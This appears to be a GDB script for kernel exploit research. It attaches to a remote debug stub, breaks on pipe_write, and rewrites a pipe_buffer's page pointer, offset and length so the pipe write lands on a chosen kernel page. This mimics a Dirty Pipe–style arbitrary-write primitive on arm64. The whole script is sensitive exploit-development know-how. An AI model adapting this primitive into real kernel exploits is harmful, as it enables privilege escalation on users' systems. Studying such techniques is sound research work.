set pagination off
set confirm off
set height 0
target remote :1247
set $pw = $pipe_write_link + $slide
printf "SLIDE=%#lx PIPE_WRITE_RT=%#lx TARGET_ALIAS=%#lx\n", $slide, $pw, $pan_alias
break *$pw
continue
printf "hit pipe_write (this is the merge write; poke now)\n"
set $pipe = (struct pipe_inode_info *)((struct file *)((struct kiocb *)$x0)->ki_filp)->private_data
set $b = (unsigned long)$pipe->bufs
printf "PIPE=%#lx BUFS=%#lx buffers=%u nrbufs=%u\n", (unsigned long)$pipe, $b, (unsigned int)$pipe->buffers, (unsigned int)$pipe->nrbufs
printf "before: page=%#lx off=%u len=%u ops=%#lx\n", *(unsigned long *)$b, *(unsigned int *)($b+8), *(unsigned int *)($b+12), *(unsigned long *)($b+16)
set $A  = $pan_alias
set $S  = $A & ~0xfffull
set $pg = (0xffffffbf00000000 | (($S - 0xffffffc000000000) >> 6))
set $off = $A & 0xfffull
printf "TARGET_ALIAS=%#lx page_base=%#lx PG=%#lx off=%#lx\n", $A, $S, $pg, $off
set *(unsigned long *)$b = $pg
set *(unsigned int *)($b + 8) = (unsigned int)$off
set *(unsigned int *)($b + 12) = 0
printf "after : page=%#lx off=%u len=%u ops=%#lx\n", *(unsigned long *)$b, *(unsigned int *)($b+8), *(unsigned int *)($b+12), *(unsigned long *)($b+16)
detach
quit
